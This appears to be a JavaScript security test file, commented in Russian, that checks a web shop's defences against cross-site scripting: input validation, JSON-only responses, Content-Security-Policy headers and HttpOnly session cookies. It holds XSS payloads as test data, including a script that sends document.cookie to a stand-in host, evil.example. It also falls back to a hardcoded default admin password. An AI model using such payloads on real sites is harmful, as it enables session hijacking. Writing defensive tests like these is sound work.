import assert from "node:assert/strict";
import { describe, test } from "node:test";
import { WEB_URL, createClient, customer, evidence, loginAsAdmin } from "./_client.js";

// Cross-Site Scripting — внедрение своего JavaScript на страницу, которую увидят другие
// (например, администратор, читающий отзывы).
// Защита: 1) поля имени/адреса не принимают < и >; 2) React экранирует любой текст при выводе;
// 3) API отдаёт только JSON с nosniff и CSP default-src 'none'; 4) CSP сайта запрещает чужие скрипты;
// 5) cookie сессии — HttpOnly, скрипт её не прочитает.

const api = createClient();
const PAYLOAD = `<script>fetch('http://evil.example/?c='+document.cookie)</script><img src=x onerror=alert(1)>`;

describe("Cross-Site Scripting (XSS)", () => {
  test("HTML в имени и адресе заказа отклоняется (400)", async () => {
    const res = await api.post("/api/orders", {
      items: [{ productId: 1, quantity: 1 }],
      customer: { ...customer, name: "<script>alert(1)</script>", address: '<img src=x onerror="alert(1)">' },
    });
    evidence("POST /api/orders name=<script>", res);
    assert.equal(res.status, 400);
    const fields = res.body.error.details.map((d) => d.field);
    assert.ok(fields.includes("customer.name") && fields.includes("customer.address"));
  });

  test("HTML в названии товара (админка) отклоняется (400)", async () => {
    const { client, csrfToken } = await loginAsAdmin();
    const res = await client.post(
      "/api/admin/products",
      { categorySlug: "fruits", name: "<svg onload=alert(1)>", price: 100, unit: "кг", country: "Казахстан" },
      { headers: { "X-CSRF-Token": csrfToken } },
    );
    evidence("POST /api/admin/products name=<svg onload>", res);
    assert.equal(res.status, 400);
  });

  test("отзыв с <script> сохраняется как ТЕКСТ и отдаётся только как JSON", async () => {
    const created = await api.post("/api/feedback", { rating: 1, message: PAYLOAD });
    evidence("POST /api/feedback message=<script>…", created);
    assert.equal(created.status, 201);

    const { client } = await loginAsAdmin();
    const res = await client.get("/api/admin/feedback");
    const stored = res.body.feedback.find((f) => f.id === created.body.feedback.id);
    assert.equal(stored.message, PAYLOAD, "текст хранится как есть — экранирует React при выводе");
    assert.match(res.headers.get("content-type"), /^application\/json/);
    assert.equal(res.headers.get("x-content-type-options"), "nosniff");
    assert.match(res.headers.get("content-security-policy"), /default-src 'none'/);
    console.log("   ↳ скриншот вывода в админке: results/screenshots/xss-feedback-escaped.png");
  });

  test("CSP сайта запрещает скрипты с чужих доменов и встраивание в iframe", async () => {
    const res = await fetch(`${WEB_URL}/healthy`);
    const csp = res.headers.get("content-security-policy") ?? "";
    console.log(`   ↳ CSP: ${csp}`);
    assert.match(csp, /default-src 'self'/);
    assert.match(csp, /script-src 'self'/);
    assert.doesNotMatch(csp, /script-src[^;]*\*/, "нет script-src *");
    assert.match(csp, /connect-src 'self'/, "украденные данные нельзя отправить fetch'ем на чужой домен");
    assert.match(csp, /frame-ancestors 'none'/);
  });

  test("cookie сессии недоступна JavaScript (HttpOnly)", async () => {
    const { client } = await loginAsAdmin();
    assert.ok(client.jar.has("bk_session"));
    const res = await createClient().post("/api/auth/login", {
      username: process.env.ADMIN_USERNAME ?? "admin",
      password: process.env.ADMIN_PASSWORD ?? "Baklazhan-Admin-2026",
    });
    const cookie = res.cookies.find((c) => c.startsWith("bk_session="));
    console.log(`   ↳ Set-Cookie: ${cookie.replace(/=[^;]+/, "=***")}`);
    assert.match(cookie, /HttpOnly/i);
    assert.match(cookie, /SameSite=Strict/i);
  });
});
